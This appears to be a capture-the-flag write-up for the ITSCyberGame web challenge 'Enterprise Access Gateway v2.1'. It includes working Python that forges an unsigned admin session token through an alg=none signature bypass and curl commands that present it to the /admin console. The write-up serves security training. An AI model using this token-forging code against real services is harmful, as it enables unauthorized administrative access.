# writeup en

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D2D9AD7BBE032DF7`
> Repository: url/raw-githubusercontent-com-c8db9e7f8c
> Original path: https://raw.githubusercontent.com/AnouarVision/ctf-writeups/dff6609cbff33e8f116a5157790641860c4357a0/ITSCyberGame/Girone_2026/3a_Giornata/Web/EnterpriseAccessGatewayv2.1/writeup-en.md
> Source: https://raw.githubusercontent.com/AnouarVision/ctf-writeups/dff6609cbff33e8f116a5157790641860c4357a0/ITSCyberGame/Girone_2026/3a_Giornata/Web/EnterpriseAccessGatewayv2.1/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

Enterprise Access Gateway v2.1 Competition: ITSCyberGame Category: Web Service: sfide.itscybergame.it:

## Concept

The cookie value is not a standard JWT but a proprietary format: a JSON payload compressed with zlib and encoded in URL-safe base64, followed by an HMAC-SHA256 signature. Decoded content: The meta.alg field indicates the signature algorithm used for validation.

## Objective

Reproduce the documented solution for writeup en and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Reconnaissance
- 1. Reconnaissance (command 2)
- 2. Analysis of the proprietary token
- 2. Analysis of the proprietary token (command 2)

## Tools

curl, python

## Phases

### recon: 1. Reconnaissance

Enumerating the application's endpoints reveals three relevant routes: The /login form accepts any username except admin, which is rejected with the message "This username is reserved". After logging in with any username (e.g. user), the server issues a sessiondata cookie:

```bash
curl -s -D - -X POST 'sfide.itscybergame.it:/login' \
  -d 'username=user' | grep 'set-cookie'
```

**Expected:** GET  /        → 200  (homepage)
GET  /login   → 200  (authentication form)
GET  /admin   → 403  (reserved console)

### recon: 1. Reconnaissance (command 2)

Enumerating the application's endpoints reveals three relevant routes: The /login form accepts any username except admin, which is rejected with the message "This username is reserved". After logging in with any username (e.g. user), the server issues a sessiondata cookie:

Documented artifact:
set-cookie: sessiondata=eJxFirsKgDAQBP9la5EgKpg...

**Expected:** GET  /        → 200  (homepage)
GET  /login   → 200  (authentication form)
GET  /admin   → 403  (reserved console)

### analysis: 2. Analysis of the proprietary token

The cookie value is not a standard JWT but a proprietary format: a JSON payload compressed with zlib and encoded in URL-safe base64, followed by an HMAC-SHA256 signature. Decoded content: The meta.alg field indicates the signature algorithm used for validation.

```python
import base64, zlib, json

raw = "eJxFirsKgDAQBP9la5EgKpg..."
payload_b64 = raw.split('.')[0].replace('-','+').replace('_','/')
payload_b64 += '=' * (4 - len(payload_b64) % 4)
data = zlib.decompress(base64.b64decode(payload_b64))
print(json.loads(data))
```

### analysis: 2. Analysis of the proprietary token (command 2)

The cookie value is not a standard JWT but a proprietary format: a JSON payload compressed with zlib and encoded in URL-safe base64, followed by an HMAC-SHA256 signature. Decoded content: The meta.alg field indicates the signature algorithm used for validation.

Documented artifact:
{
  "meta": {"alg": "HS256", "build": "2004.09"},
  "data": {
    "sub": "user",
    "role": "user",
    "tier": "standard",
    "scope": ["panel"]
  }
}

### exploitation: 3. `alg=none` attack

The vulnerability is classic: the server reads the alg field from the token (controlled by the attacker) and uses it to decide how to validate the signature. Setting "alg": "none" and providing an empty signature causes the server to skip cryptographic verification entirely. Forge a token with admin privileges:

```python
import base64, zlib, json

payload = {
    "meta": {"alg": "none", "build": "2004.09"},
    "data": {
        "sub": "administrator",
        "role": "admin",
        "tier": "elevated",
        "scope": ["panel", "admin"]
    }
}

compressed = zlib.compress(json.dumps(payload, separators=(',',':')).encode())
encoded = base64.b64encode(compressed).decode()
encoded = encoded.replace('+', '-').replace('/', '_').rstrip('=')

# Empty signature = just the trailing dot separator
forged_token = encoded + "."
print(forged_token)
```

### analysis: 4. Accessing the reserved console

The server accepts the unsigned token, recognizes role: admin and displays the Reserved Console containing the flag.

```bash
curl -s -b "sessiondata=eJw1i0EKgDAMBP-yZ5EiXvQr...." \
  'sfide.itscybergame.it:/admin'
```

## Source

- Repository: `url/raw-githubusercontent-com-c8db9e7f8c`
- Path: `https://raw.githubusercontent.com/AnouarVision/ctf-writeups/dff6609cbff33e8f116a5157790641860c4357a0/ITSCyberGame/Girone_2026/3a_Giornata/Web/EnterpriseAccessGatewayv2.1/writeup-en.md`
- Commit: ``
- URL: https://raw.githubusercontent.com/AnouarVision/ctf-writeups/dff6609cbff33e8f116a5157790641860c4357a0/ITSCyberGame/Girone_2026/3a_Giornata/Web/EnterpriseAccessGatewayv2.1/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
